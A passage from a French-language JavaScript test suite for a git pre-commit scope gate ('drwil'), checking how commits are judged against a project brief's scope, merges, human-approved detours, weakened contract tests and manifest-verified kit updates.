  assert.deepEqual(staged.sort(), ["outils/x.js", "src/c.js"]);
  ecrireEtat(racine, "SCOPING");
  const enCadrage = checkScope(racine, { cfg: { scopeGate: "blocking" }, staged });
  assert.equal(enCadrage.status, "fail");
  assert.match(enCadrage.problems[0], /^1 fichier\(s\) hors fiches commité\(s\) en SCOPING/);
  ecrireEtat(racine, "BUILD");
  const enBuild = checkScope(racine, { cfg: { scopeGate: "blocking" }, staged });
  assert.equal(enBuild.problems.length, 1, enBuild.problems.join("\n"));
  assert.match(enBuild.problems[0], /^src\/c\.js : hors du cadrage/);
});

test("QUA-111 : fusion : un fichier supprimé par la branche principale passe comme apporté", () => {
  const racine = depot();
  ecrire(racine, "src/d.js", "d\n");
  commiter(racine, "d");
  fusion(racine, {
    surMain: () => {
      git(racine, "rm", "-q", "src/d.js");
      git(racine, "commit", "-q", "-m", "retire d");
    },
  });
  assert.deepEqual(indexes(racine), ["src/d.js"]);
  ecrireEtat(racine, "SCOPING");
  assert.deepEqual(checkScope(racine, { cfg: { scopeGate: "blocking" }, staged: ["src/d.js"] }).problems, []);
  // Un chemin que git refuse de lire (hors du dépôt) : la comparaison échoue, le fichier reste jugé (QUA-013).
  const illisible = checkScope(racine, { cfg: { scopeGate: "blocking" }, staged: ["src/d.js", "../dehors.js"] });
  assert.match(illisible.problems[0], /^1 fichier\(s\) hors fiches/);
});

test("QUA-111 : hors fusion, rien ne change ; un parent illisible juge le fichier, jamais ne le laisse passer (QUA-013)", () => {
  const racine = depot();
  ecrire(racine, "src/a.js", "a\n");
  git(racine, "add", "src/a.js");
  ecrireEtat(racine, "SCOPING");
  const ordinaire = checkScope(racine, { cfg: { scopeGate: "blocking" }, staged: ["src/a.js"] });
  assert.equal(ordinaire.status, "fail");
  assert.match(ordinaire.problems[0], /SCOPING/);
  // MERGE_HEAD vers un commit inexistant : la comparaison échoue, le fichier reste jugé.
  writeFileSync(join(racine, ".git", "MERGE_HEAD"), `${"0".repeat(40)}\n`);
  assert.equal(checkScope(racine, { cfg: { scopeGate: "blocking" }, staged: ["src/a.js"] }).status, "fail");
});

test("QUA-117 : chantier rouvert, un correctif qui change les règles du jeu attend le oui de l'humain ; un correctif ordinaire passe — en anglais aussi", () => {
  const state = { ...etat("BUILD"), reopened: { pr: 42 } };
  const patterns = [".githooks/x.mjs", "src/a.js", "docs/contracts.md", ".github/workflows/ci.yml", ".drwil/ia-first.json"];
  const files = [".githooks/x.mjs", "src/a.js", "docs/contracts.md", ".github/workflows/ci.yml", ".drwil/ia-first.json"];
  const fr = checkIndex({ files, state, patterns, cfg: {} });
  assert.deepEqual(
    fr.map((p) => p.split(" : ")[0]),
    [".githooks/x.mjs", "docs/contracts.md", ".github/workflows/ci.yml", ".drwil/ia-first.json"],
  );
  assert.match(
    fr[0],
    /un correctif de réouverture qui change les règles du jeu \(contrat existant modifié ou retiré, hook, seuil, barrière, CI\) demande le oui de l'humain — `node \.githooks\/detour\.mjs allow`/,
  );
  // La source du gabarit d'une copie déclarée change les règles comme la copie.
  const miroirs = { scopeMirrors: [{ from: "gabarit/", to: "" }] };
  assert.equal(checkIndex({ files: ["gabarit/.githooks/y.mjs"], state, patterns: ["gabarit/**"], cfg: miroirs }).length, 1);
  assert.deepEqual(checkIndex({ files: ["src/a.js"], state, patterns, cfg: {} }), [], "correctif ordinaire : personne");
  const en = checkIndex({ files, state, patterns, cfg: { lang: "en" } });
  assert.match(en[0], /^\.githooks\/x\.mjs: a reopening fix that changes the rules .* needs the human's yes/);
  assert.deepEqual(checkIndex({ files, state: { ...state, reopened: { pr: 42, human: true } }, patterns, cfg: {} }), []);
});

test("QUA-117 : l'accord du relecteur vaut le oui au détour et à la réouverture ; refusé, sa raison suit chaque fichier, et le reste est jugé", () => {
  for (const exception of [{ reopened: { pr: 42 } }, { detour: { branch: "detour/x" } }]) {
    const entree = {
      files: [".githooks/x.mjs", ".drwil/ia-first.json", "src/hors.js"],
      state: { ...etat("BUILD"), ...exception },
      patterns: [".githooks/x.mjs", ".drwil/ia-first.json"],
      cfg: {},
    };
    const refuse = checkIndex({ ...entree, accord: () => " — aucun accord" });
    assert.equal(refuse.length, 3);
    assert.equal(refuse.filter((p) => p.endsWith(" — aucun accord")).length, 2);
    const accorde = checkIndex({ ...entree, accord: () => null });
    assert.equal(accorde.length, 1, "l'accord n'élargit pas le cadrage");
    assert.match(accorde[0], /^src\/hors\.js : hors du cadrage/);
    let demande = 0;
    checkIndex({ ...entree, files: ["src/hors.js"], accord: () => demande++ });
    assert.equal(demande, 0, "sans règle touchée, aucun accord n'est cherché");
  }
});

test("QUA-117 : un test ajouté ou corrigé n'est pas une règle ; un test de contrat affaibli attend le oui, au détour comme à la réouverture — en anglais aussi", () => {
  const patterns = [".githooks/x.test.mjs"];
  const files = [".githooks/x.test.mjs"];
  for (const exception of [{ reopened: { pr: 42 } }, { detour: { branch: "detour/x" } }]) {
    const state = { ...etat("BUILD"), ...exception };
    assert.deepEqual(checkIndex({ files, state, patterns, cfg: {}, weakened: () => [] }), []);
    assert.deepEqual(checkIndex({ files, state, patterns, cfg: {} }), [], "sans lecture du diff : rien de reproché");
    const fr = checkIndex({ files, state, patterns, cfg: {}, weakened: () => ["QUA-001 : a"] });
    assert.equal(fr.length, 1);
    assert.match(fr[0], /^\.githooks\/x\.test\.mjs : QUA-001 : a — test de contrat retiré ou affaibli .*detour\.mjs allow/);
    assert.match(
      checkIndex({ files, state, patterns, cfg: { lang: "en" }, weakened: () => ["QUA-001 : a"] })[0],
      /contract test removed or weakened/,
    );
    assert.deepEqual(
      checkIndex({
        files,
        state: { ...state, [Object.keys(exception)[0]]: { human: true } },
        patterns,
        cfg: {},
        weakened: () => ["QUA-001 : a"],
      }),
      [],
    );
  }
});

test("QUA-117 : pre-commit réel : un test de contrat affaibli dans l'index est refusé et nommé, un test ajouté passe", () => {
  const racine = depot([".githooks/t.test.mjs"]);
  ecrire(racine, ".drwil/state.json", JSON.stringify({ ...etat("BUILD"), reopened: { pr: 42 } }));
  const test = (extra) => `test("QUA-001 : a", () => {\n  assert.ok(1);\n  assert.ok(2);${extra}\n});\n`;
  ecrire(racine, ".githooks/t.test.mjs", test(""));
  git(racine, "add", ".githooks/t.test.mjs");
  git(racine, "commit", "-q", "-m", "t");
  ecrire(racine, ".githooks/t.test.mjs", `${test("")}test("QUA-002 : b", () => {\n  assert.ok(1);\n});\n`);
  git(racine, "add", ".githooks/t.test.mjs");
  assert.deepEqual(checkScope(racine, { cfg: { scopeGate: "blocking" }, staged: [".githooks/t.test.mjs"] }).problems, [], "ajout : libre");
  ecrire(racine, ".githooks/t.test.mjs", 'test("QUA-001 : a", () => {\n  assert.ok(1);\n});\n');
  git(racine, "add", ".githooks/t.test.mjs");
  assert.match(
    checkScope(racine, { cfg: { scopeGate: "blocking" }, staged: [".githooks/t.test.mjs"] }).problems.join("\n"),
    /QUA-001 : a — test de contrat/,
  );
});

test("QUA-117 : chantier rouvert, un ajout pur au registre passe sans le oui ; modifier un contrat l'attend ; le oui se donne dans un terminal", async () => {
  const rouvert = () => {
    const racine = depotEnDetour();
    ecrire(racine, ".drwil/state.json", JSON.stringify({ ...etat("BUILD"), reopened: { pr: 42 } }));
    return racine;
  };
  assert.deepEqual(indexer(rouvert(), registre(contrat("QUA-001", "une règle."), contrat("QUA-002", "nouvelle."))), []);
  const refus = indexer(rouvert(), registre(contrat("QUA-001", "une règle changée.")));
  assert.equal(refus.length, 1);
  assert.match(refus[0], /^docs\/contracts\.md : un correctif de réouverture qui change les règles du jeu/);

  const racine = rouvert();
  assert.match((await allow(racine)).message, /terminal interactif/, "sans terminal, aucun oui");
  const questions = [];
  const non = await allow(racine, {
    tty: true,
    confirm: async (q) => {
      questions.push(q);
      return false;
    },
  });
  assert.equal(non.code, 1);
  assert.match(
    questions[0],
    /Le correctif de la réouverture de docs\/projects\/exemple\.md change les règles du jeu\. L'autoriser \? Retapez DETOUR/,
  );
  assert.deepEqual(readState(racine).state.reopened, { pr: 42 }, "refus : rien d'écrit");
  const oui = await allow(racine, { tty: true, confirm: async () => true });
  assert.equal(oui.code, 0);
  assert.match(oui.message, /réouverture de docs\/projects\/exemple\.md autorisée à changer les règles du jeu/);
  assert.deepEqual(readState(racine).state.reopened, { pr: 42, human: true });
  assert.deepEqual(indexer(racine, registre(contrat("QUA-001", "une règle changée."))), [], "après le oui, le correctif passe");
});

test("QUA-172 : en SCOPING le registre des contrats s'écrit comme une fiche ; en BUILD il reste soumis au cadrage — en anglais aussi", () => {
  const registre = "docs/contracts.md";
  assert.deepEqual(checkIndex({ files: [FICHE, registre], state: etat("SCOPING"), patterns: [] }), []);
  assert.match(checkIndex({ files: [registre, "src/a.js"], state: etat("SCOPING"), patterns: [] }).join("\n"), /1 fichier/);
  assert.match(checkIndex({ files: [registre], state: etat("BUILD"), patterns: ["src/a.js"] })[0], /contracts\.md.*hors du cadrage/);
  assert.match(checkIndex({ files: [registre], state: etat("CLOSING"), patterns: [] })[0], /CLOSING/);
  assert.deepEqual(checkIndex({ files: [registre], state: etat("BUILD"), patterns: [registre] }), []);
  // Source d'un gabarit déclaré (scopeMirrors) : la copie d'un registre n'est pas le registre.
  const cfg = { lang: "en", dirs: { contracts: "docs/ctr.md" } };
  assert.deepEqual(checkIndex({ files: ["docs/ctr.md"], state: etat("SCOPING"), patterns: [], cfg }), []);
  assert.match(checkIndex({ files: ["docs/contracts.md"], state: etat("SCOPING"), patterns: [], cfg })[0], /only the BUILD activity/);
});

test("QUA-172 : branche : un commit sans trailer qui n'écrit que le registre passe, le reste du même commit reste signalé", () => {
  const racine = depot(["src/a.js"]);
  git(racine, "checkout", "-q", "-b", "chantier");
  ecrire(racine, "docs/contracts.md", "## QUA-900 — Nouveau\n");
  git(racine, "add", ".");
  git(racine, "commit", "-q", "-m", "registre seul, en cadrage");
  const cfg = { scopeGate: "blocking" };
  const env = { DRWIL_BASE: "main" };
  assert.equal(checkScope(racine, { cfg, env }).status, "ok");

  ecrire(racine, "docs/contracts.md", "## QUA-900 — Nouveau\n\nplus\n");
  ecrire(racine, "src/b.js", "b\n");
  git(racine, "add", ".");
  git(racine, "commit", "-q", "-m", "registre et code, sans trailer");
  const r = checkScope(racine, { cfg, env });
  assert.equal(r.status, "fail");
  assert.match(r.problems.join("\n"), /1 fichier\(s\) hors fiches sans trailer/);

  // Avec trailer (BUILD), le registre est jugé contre le cadrage du parent.
  const autre = depot(["src/a.js"]);
  git(autre, "checkout", "-q", "-b", "chantier");
  ecrire(autre, "docs/contracts.md", "## QUA-900 — Nouveau\n");
  git(autre, "add", ".");
  git(autre, "commit", "-q", "-m", "registre en BUILD\n\nDrwil-Brief: docs/projects/exemple.md");
  assert.match(checkScope(autre, { cfg, env }).problems.join("\n"), /docs\/contracts\.md hors du cadrage/);
});

test("QUA-213 : un commit qui change le bloc scope de la fiche active avertit avec les chemins, quel que soit le réglage — en anglais aussi", () => {
  const racine = depot(["src/a.js"]);
  ecrireEtat(racine, "BUILD");
  ecrire(racine, FICHE, fiche(["src/a.js", "src/b.js"]));
  git(racine, "add", FICHE);
  for (const scopeGate of [undefined, "warning", "blocking", "off"]) {
    const r = checkScope(racine, { cfg: { scopeGate }, staged: [FICHE] });
    assert.notEqual(r.status, "fail", "l'avertissement n'échoue jamais seul");
    assert.match(
      r.problems.join("\n"),
      /ATTENTION — le cadrage de docs\/projects\/exemple\.md change ; chemins ajoutés : src\/b\.js .*QUA-214/,
      `scopeGate ${scopeGate}`,
    );
  }
  const en = checkScope(racine, { cfg: { lang: "en" }, staged: [FICHE] });
  assert.match(en.problems.join("\n"), /WARNING — the scope of .* changes; paths added: src\/b\.js/);
  ecrire(racine, FICHE, fiche(["src/b.js"]));
  git(racine, "add", FICHE);
  assert.match(checkScope(racine, { cfg: {}, staged: [FICHE] }).problems.join("\n"), /ajoutés : src\/b\.js ; chemins retirés : src\/a\.js/);
  assert.match(
    checkScope(racine, { cfg: { lang: "en" }, staged: [FICHE] }).problems.join("\n"),
    /paths added: src\/b\.js; paths removed: src\/a\.js/,
  );
  ecrire(racine, FICHE, fiche([]));
  git(racine, "add", FICHE);
  const retrait = checkScope(racine, { cfg: {}, staged: [FICHE] }).problems.join("\n");
  assert.match(retrait, /change ; chemins retirés : src\/a\.js/);
  assert.doesNotMatch(retrait, /ajoutés/);
  assert.doesNotMatch(checkScope(racine, { cfg: { lang: "en" }, staged: [FICHE] }).problems.join("\n"), /paths added/);
});

test("QUA-213 : pas d'avertissement sans changement du bloc scope (texte de la fiche seul, autre fichier, fiche créée)", () => {
  const racine = depot(["src/a.js"]);
  ecrireEtat(racine, "BUILD");
  ecrire(racine, FICHE, fiche(["src/a.js"]) + "\nUne remarque.\n");
  ecrire(racine, "src/a.js", "x\n");
  git(racine, "add", ".");
  assert.deepEqual(checkScope(racine, { cfg: {}, staged: [FICHE, "src/a.js"] }).problems, []);
  git(racine, "commit", "-q", "-m", "texte");
  git(racine, "rm", "-q", "--cached", FICHE);
  assert.deepEqual(
    checkScope(racine, { cfg: {}, staged: [FICHE] }).problems.filter((p) => /ATTENTION/.test(p)),
    [],
  );
});

test("QUA-016 : en BUILD, une fiche ou une intention créée ou modifiée se commite sans changer l'état ni la fiche active ; au rejeu de la branche aussi", () => {
  const racine = depot(["src/a.js"]);
  git(racine, "checkout", "-q", "-b", "chantier");
  ecrireEtat(racine, "BUILD");
  const avant = readFileSync(join(racine, ".drwil/state.json"), "utf8");
  const cadrage = ["docs/projects/nouvelle.md", "docs/intentions/idee.md", "docs/projects/autre.md"];
  ecrire(racine, cadrage[0], fiche(["src/b.js"]));
  ecrire(racine, cadrage[1], "# Intention : idée\n");
  ecrire(racine, cadrage[2], "# Projet : autre\n");
  git(racine, "add", ...cadrage);
  const r = checkScope(racine, { cfg: { scopeGate: "blocking" }, staged: cadrage });
  assert.equal(r.status, "ok");
  assert.deepEqual(r.problems, [], "aucun refus, aucun avertissement d'élargissement : la fiche active n'est pas touchée");
  git(racine, "commit", "-q", "-m", "cadrage en BUILD\n\nDrwil-Brief: docs/projects/exemple.md");
  ecrire(racine, cadrage[1], "# Intention : idée\n\nPrécisée.\n");
  git(racine, "add", cadrage[1]);
  assert.deepEqual(checkScope(racine, { cfg: { scopeGate: "blocking" }, staged: [cadrage[1]] }).problems, [], "intention modifiée");
  git(racine, "commit", "-q", "-m", "intention précisée\n\nDrwil-Brief: docs/projects/exemple.md");
  assert.equal(readFileSync(join(racine, ".drwil/state.json"), "utf8"), avant, "état inchangé");
  assert.equal(readState(racine).state.active_brief, FICHE, "fiche active inchangée");
  const rejeu = checkScope(racine, { cfg: { scopeGate: "blocking" }, env: { DRWIL_BASE: "main" } });
  assert.equal(rejeu.status, "ok", rejeu.problems.join("\n"));
});

test("QUA-016 : le cadrage commité en BUILD ne couvre pas le chantier : un code cadré par la nouvelle fiche reste refusé, au commit comme au rejeu", () => {
  const racine = depot(["src/a.js"]);
  git(racine, "checkout", "-q", "-b", "chantier");
  ecrireEtat(racine, "BUILD");
  ecrire(racine, "docs/projects/nouvelle.md", fiche(["src/b.js"]));
  git(racine, "add", ".");
  git(racine, "commit", "-q", "-m", "cadrage en BUILD\n\nDrwil-Brief: docs/projects/exemple.md");
  ecrire(racine, "src/b.js", "b\n");
  git(racine, "add", "src/b.js");
  const r = checkScope(racine, { cfg: { scopeGate: "blocking" }, staged: ["src/b.js"] });
  assert.equal(r.status, "fail");
  assert.match(r.problems.join("\n"), /src\/b\.js : hors du cadrage de docs\/projects\/exemple\.md/);
  git(racine, "commit", "-q", "-m", "code de la fiche cadrée\n\nDrwil-Brief: docs/projects/exemple.md");
  const rejeu = checkScope(racine, { cfg: { scopeGate: "blocking" }, env: { DRWIL_BASE: "main" } });
  assert.equal(rejeu.status, "fail");
  assert.match(rejeu.problems.join("\n"), /src\/b\.js hors du cadrage de docs\/projects\/exemple\.md/);
});

test("QUA-016 : en BUILD, le registre des contrats reste refusé hors du périmètre, même commité avec une fiche de cadrage", () => {
  const racine = depot(["src/a.js"]);
  ecrireEtat(racine, "BUILD");
  ecrire(racine, "docs/projects/nouvelle.md", fiche(["src/b.js"]));
  ecrire(racine, "docs/contracts.md", "## QUA-900 — Nouveau\n");
  git(racine, "add", ".");
  const r = checkScope(racine, { cfg: { scopeGate: "blocking" }, staged: ["docs/projects/nouvelle.md", "docs/contracts.md"] });
  assert.equal(r.status, "fail");
  assert.equal(r.problems.length, 1, r.problems.join("\n"));
  assert.match(r.problems[0], /docs\/contracts\.md : hors du cadrage/);
});

test("QUA-214 : la consigne du compte rendu de fin de tâche cite les chemins ajoutés au bloc scope, dépôt et gabarit ; l'avertissement la rappelle", () => {
  const racine = join(dirname(fileURLToPath(import.meta.url)), "..");
  const gabarit = "packages/drwil/templates/common/base/";
  const lire = (f) => readFileSync(join(racine, f), "utf8").replace(/\s+/g, " ");
  assert.match(lire("AGENTS.md"), /Compte rendu de fin de tâche[^-]*chemins ajoutés au bloc `scope` de la fiche et raison \(QUA-214\)/);
  assert.match(lire(`${gabarit}AGENTS.md`), /End-of-task report[^-]*paths added to the brief's `scope` block and why/);
  for (const f of ["docs/ia-first/8-conduct-rules.md", `${gabarit}docs/ia-first/8-conduct-rules.md`])
    assert.match(lire(f), /End-of-task report.*the paths added to the brief's `scope` block with the reason/);
  for (const lang of ["fr", "en"]) assert.match(TEXTS[lang].widened("f.md", ["a"], []), /QUA-214/);
});

const sha = (texte) => createHash("sha256").update(texte).digest("hex");
const MANIFESTE = ".drwil/installed-files.json";
const ecrireManifeste = (racine, contenus) =>
  ecrire(racine, MANIFESTE, JSON.stringify(Object.fromEntries(Object.entries(contenus).map(([f, c]) => [f, sha(c)])), null, 2) + "\n");

/** Projet équipé : hooks et recette au manifeste, enregistrés dans le premier commit (branche main), puis branche de mise à jour. */
function projetEquipe(config = { scopeGate: "blocking", layers: [], checks: [{ id: "a" }] }) {
  const racine = depot();
  const ancien = {
    ".githooks/pre-push": "ancien hook\n",
    ".githooks/obsolete.mjs": "obsolete\n",
    "docs/recipes/x.md": "ancienne recette\n",
  };
  for (const [f, c] of Object.entries(ancien)) ecrire(racine, f, c);
  ecrireManifeste(racine, ancien);
  ecrire(racine, ".drwil/ia-first.json", JSON.stringify(config));
  git(racine, "add", ".");
  git(racine, "commit", "-q", "-m", "kit ancien");
  git(racine, "checkout", "-q", "-b", "workstream/kit-update");
  return racine;
}

/** Applique une mise à jour du kit : nouveau contenu des hooks, manifeste recalculé, obsolète retiré. */
function appliquerMiseAJour(racine, { extra = {}, config } = {}) {
  const nouveau = { ".githooks/pre-push": "nouveau hook\n", "docs/recipes/x.md": "nouvelle recette\n" };
  for (const [f, c] of Object.entries(nouveau)) ecrire(racine, f, c);
  rmSync(join(racine, ".githooks/obsolete.mjs"));
  ecrireManifeste(racine, nouveau);
  ecrire(racine, ".drwil/install.json", '{"format":1,"version":"2.0.0"}\n');
  if (config) ecrire(racine, ".drwil/ia-first.json", JSON.stringify(config));
  for (const [f, c] of Object.entries(extra)) ecrire(racine, f, c);
  git(racine, "add", "-A");
  return git(racine, "diff", "--cached", "--name-only").split("\n");
}

const MAJ = { DRWIL_KIT_UPDATE: "2.0.0" };
const blocage = { cfg: { scopeGate: "blocking" } };
const commiterMaj = (racine, trailer) =>
  git(racine, "commit", "-q", "-m", "Mise à jour du kit", ...(trailer ? ["-m", `Drwil-Kit-Update: 2.0.0`] : []));

test("QUA-238 : la mise à jour commitée par init passe la barrière au commit et au rejeu, en SCOPING bloquant", () => {
  const racine = projetEquipe();
  const fichiers = appliquerMiseAJour(racine);
  assert.equal(
    checkScope(racine, { ...blocage, staged: fichiers }).status,
    "fail",
    "sans le signal de init, 5 fichiers de mécanique sont refusés",
  );
  assert.deepEqual(checkScope(racine, { ...blocage, staged: fichiers, env: MAJ }).problems, []);
  commiterMaj(racine, true);
  assert.deepEqual(checkScope(racine, { ...blocage, env: { DRWIL_BASE: "main" } }).problems, []);
  assert.equal(checkScope(racine, { ...blocage, env: { DRWIL_BASE: "main" } }).status, "ok");
});

test("QUA-238 : un fichier du kit de plus de 1 Mio se lit par Git comme un autre : expliqué par le manifeste, refusé s'il en diffère", () => {
  const racine = projetEquipe();
  const gros = "// une ligne du fichier commun\n".repeat(40_000);
  assert.ok(Buffer.byteLength(gros) > 1024 * 1024);
  const commun = ".githooks/drwil.mjs";
  const manifeste = JSON.stringify({ [commun]: createHash("sha256").update(gros).digest("hex") });
  ecrire(racine, commun, gros);
  ecrire(racine, ".drwil/installed-files.json", manifeste);
  git(racine, "add", "-A");
  assert.deepEqual(nonKitFiles(racine, "HEAD", null, [commun]), []);
  ecrire(racine, commun, gros + "// une ligne à la main\n");
  git(racine, "add", "-A");
  assert.deepEqual(nonKitFiles(racine, "HEAD", null, [commun]), [commun]);
});

test("QUA-238 : un fichier de mécanique modifié à la main reste refusé en SCOPING, avec ou sans trailer, avec ou sans le signal de init", () => {
  const racine = projetEquipe();
  ecrire(racine, ".githooks/pre-push", "édité à la main\n");
  git(racine, "add", "-A");
  const attendu = /fichier\(s\) hors fiches commité\(s\) en SCOPING.*npx drwil init/;
  assert.match(checkScope(racine, { ...blocage, staged: [".githooks/pre-push"] }).problems.join("\n"), attendu);
  const signal = checkScope(racine, { ...blocage, staged: [".githooks/pre-push"], env: MAJ });
  assert.equal(signal.status, "fail", "la variable ne vaut pas sans l'empreinte du manifeste");
  commiterMaj(racine, true);
  const rejeu = checkScope(racine, { ...blocage, env: { DRWIL_BASE: "main" } });
  assert.equal(rejeu.status, "fail");
  assert.match(rejeu.problems.join("\n"), /1 fichier\(s\) hors fiches sans trailer Drwil-Brief/);
});

test("QUA-238 : dans le commit de mise à jour, un fichier hors manifeste, un retrait d'un fichier modifié ou une garde coupée restent jugés", () => {
  const cas = [
    { nom: "fichier hors manifeste", options: { extra: { "src/x.js": "x\n" } }, motif: /1 fichier\(s\)/ },
    { nom: "garde coupée", options: { config: { scopeGate: "off", layers: [], checks: [{ id: "a" }] } }, motif: /1 fichier\(s\)/ },
    { nom: "réglage de garde retiré", options: { config: { layers: [], checks: [{ id: "a" }] } }, motif: /1 fichier\(s\)/ },
    { nom: "contrôle du projet retiré", options: { config: { scopeGate: "blocking", layers: [] } }, motif: /1 fichier\(s\)/ },
    {
      nom: "contrôle du projet remplacé",
      options: { config: { scopeGate: "blocking", layers: [], checks: [{ id: "b" }] } },
      motif: /1 fichier\(s\)/,
    },
    {
      nom: "garde ajoutée coupée",
      options: { config: { scopeGate: "blocking", layers: [], checks: [{ id: "a" }], transitions: "agent" } },
      motif: /1 fichier\(s\)/,
    },
  ];
  for (const { nom, options, motif } of cas) {
    const racine = projetEquipe();
    const fichiers = appliquerMiseAJour(racine, options);
    const r = checkScope(racine, { ...blocage, staged: fichiers, env: MAJ });
    assert.equal(r.status, "fail", nom);
    assert.match(r.problems.join("\n"), motif, nom);
    commiterMaj(racine, true);
    assert.equal(checkScope(racine, { ...blocage, env: { DRWIL_BASE: "main" } }).status, "fail", `${nom} (rejeu)`);
  }
  // Un obsolète modifié à la main depuis l'installation n'est pas un retrait du kit.
  const racine = projetEquipe();
  ecrire(racine, ".githooks/obsolete.mjs", "modifié\n");
  git(racine, "commit", "-q", "-am", "retouche", "--allow-empty");
  const fichiers = appliquerMiseAJour(racine);
  assert.equal(checkScope(racine, { ...blocage, staged: fichiers, env: MAJ }).status, "fail");
});

test("QUA-238 : la configuration recalculée par init, un contrôle et un réglage ajoutés passent ; la pile et les couches changent librement", () => {
  const racine = projetEquipe();
  const config = {
    scopeGate: "blocking",
    layers: ["app"],
    stack: [{ path: "app" }],
    checks: [{ id: "a" }, { id: "taille-kit" }],
    release: { mode: "solo" },
  };
  const fichiers = appliquerMiseAJour(racine, { config });
  assert.deepEqual(checkScope(racine, { ...blocage, staged: fichiers, env: MAJ }).problems, []);
  commiterMaj(racine, true);
  assert.equal(checkScope(racine, { ...blocage, env: { DRWIL_BASE: "main" } }).status, "ok");
});

test("QUA-238 : un manifeste ou une configuration illisibles dans le commit de mise à jour ne reconnaissent aucun fichier", () => {
  for (const [nom, ecrireCorps] of [
    ["manifeste non JSON", (racine) => ecrire(racine, MANIFESTE, "{")],
    ["manifeste tableau", (racine) => ecrire(racine, MANIFESTE, "[]")],
    ["configuration non JSON", (racine) => ecrire(racine, ".drwil/ia-first.json", "{")],
    ["configuration tableau", (racine) => ecrire(racine, ".drwil/ia-first.json", "[]")],
    [
      "contrôles devenus un objet",
      (racine) => ecrire(racine, ".drwil/ia-first.json", JSON.stringify({ scopeGate: "blocking", layers: [], checks: {} })),
    ],
  ]) {
    const racine = projetEquipe();
    const fichiers = appliquerMiseAJour(racine);
    ecrireCorps(racine);
    git(racine, "add", "-A");
    const r = checkScope(racine, { ...blocage, staged: [...fichiers, ".drwil/ia-first.json"], env: MAJ });
    assert.equal(r.status, "fail", nom);
  }
});

test("QUA-238 : des contrôles absents avant la mise à jour ne se reconnaissent pas comme une liste complétée", () => {
  const racine = projetEquipe({ scopeGate: "blocking", layers: [], checks: "aucun" });
  const fichiers = appliquerMiseAJour(racine, { config: { scopeGate: "blocking", layers: [], checks: [{ id: "taille-kit" }] } });
  assert.equal(checkScope(racine, { ...blocage, staged: fichiers, env: MAJ }).status, "fail");
});

test('QUA-238 : la mise à jour qui fait passer les `paths` d\'un contrôle du kit de `["**"]` aux chemins calculés passe ; tout autre changement de contrôle reste jugé', () => {
  const avant = [
    { id: "a", run: "x" },
    { id: "coverage-root", run: "npx vitest run --coverage", paths: ["**"] },
    { id: "coverage-diff-api", run: "diff-cover x", cwd: "api", paths: ["**"] },
    { id: "e2e", run: "npx playwright test", paths: ["**"] },
    { id: "lint", run: "npx biome check", paths: ["**"] },
  ];
  const equipe = () => {
    const racine = projetEquipe({ scopeGate: "blocking", layers: [], checks: avant });
    // Le code du projet est sur la branche principale, avant la branche de mise à jour.
    git(racine, "checkout", "-q", "main");
    for (const f of ["src/a.js", "api/b.js", "package.json", "README.md"]) ecrire(racine, f, "x\n");
    git(racine, "add", "-A");
    git(racine, "commit", "-q", "-m", "code du projet");
    git(racine, "checkout", "-q", "-B", "workstream/kit-update");
    return racine;
  };
  const calcules = ["*.json", "api/**", "src/**"];
  const repathe = (changer) => {
    const checks = avant.map((c) => ({ ...c }));
    changer(checks);
    return { scopeGate: "blocking", layers: [], checks };
  };
  const admis = repathe((c) => {
    c[1].paths = calcules;
    c[2].paths = ["api/**"];
    c[3].paths = calcules;
  });
  const racine = equipe();
  const fichiers = appliquerMiseAJour(racine, { config: admis });
  assert.deepEqual(checkScope(racine, { ...blocage, staged: fichiers, env: MAJ }).problems, []);
  commiterMaj(racine, true);
  assert.equal(checkScope(racine, { ...blocage, env: { DRWIL_BASE: "main" } }).status, "ok", "au rejeu de la branche aussi");
  const refus = [
    ["chemins autres que ceux du kit", (c) => (c[1].paths = ["src/**"])],
    ["chemins et commande changés", (c) => Object.assign(c[1], { paths: calcules, run: "npx vitest run" })],
    ["contrôle du projet resserré", (c) => (c[4].paths = calcules)],
    ["chemins du kit plus tout le dépôt", (c) => Object.assign(c[3], { paths: ["**", ...calcules] })],
  ];
  for (const [nom, changer] of refus) {
    const r = equipe();
    const f = appliquerMiseAJour(r, { config: repathe(changer) });
    assert.equal(checkScope(r, { ...blocage, staged: f, env: MAJ }).status, "fail", nom);
    commiterMaj(r, true);
    assert.equal(checkScope(r, { ...blocage, env: { DRWIL_BASE: "main" } }).status, "fail", `${nom} (rejeu)`);
  }
});

/** Commit d'installation dans un dépôt existant : parent sans manifeste, kit, manifeste et configuration créés. */
function appliquerInstallation({ extra = {}, config = { scopeGate: "blocking", layers: [], checks: [{ id: "a" }] } } = {}) {
  const racine = depot();
  git(racine, "checkout", "-q", "-b", "workstream/kit-installation");
  const kit = { ".githooks/pre-push": "hook\n", "docs/recipes/x.md": "recette\n" };
  for (const [f, c] of Object.entries(kit)) ecrire(racine, f, c);
  ecrireManifeste(racine, kit);
  ecrire(racine, ".drwil/install.json", '{"format":1,"version":"2.0.0"}\n');
  ecrire(racine, ".drwil/ia-first.json", JSON.stringify(config));
  for (const [f, c] of Object.entries(extra)) ecrire(racine, f, c);
  git(racine, "add", "-A");
  return { racine, fichiers: git(racine, "diff", "--cached", "--name-only").split("\n") };
}

test("QUA-238 : le commit d'installation de init (parent sans manifeste, configuration créée) passe la barrière au commit et au rejeu", () => {
  const { racine, fichiers } = appliquerInstallation();
  assert.equal(checkScope(racine, { ...blocage, staged: fichiers }).status, "fail", "sans le signal de init, refusé en SCOPING");
  assert.deepEqual(checkScope(racine, { ...blocage, staged: fichiers, env: MAJ }).problems, []);
  commiterMaj(racine, true);
  assert.equal(checkScope(racine, { ...blocage, env: { DRWIL_BASE: "main" } }).status, "ok");
});

test("QUA-238 : dans le commit d'installation, un fichier hors manifeste ou une garde coupée dans la configuration créée restent refusés", () => {
  for (const [nom, options] of [
    ["fichier hors manifeste", { extra: { "src/x.js": "x\n" } }],
    ["barrière coupée", { config: { scopeGate: "off", layers: [] } }],
    ["transitions laissées à l'agent", { config: { scopeGate: "blocking", transitions: "agent" } }],
  ]) {
    const { racine, fichiers } = appliquerInstallation(options);
    const r = checkScope(racine, { ...blocage, staged: fichiers, env: MAJ });
    assert.equal(r.status, "fail", nom);
    assert.match(r.problems.join("\n"), /1 fichier\(s\)/, nom);
    commiterMaj(racine, true);
    assert.equal(checkScope(racine, { ...blocage, env: { DRWIL_BASE: "main" } }).status, "fail", `${nom} (rejeu)`);
  }
  // Seul un parent sans manifeste vaut installation : une configuration créée par une mise à jour reste refusée.
  const racine = projetEquipe();
  git(racine, "rm", "-q", ".drwil/ia-first.json");
  git(racine, "commit", "-q", "-m", "configuration retirée");
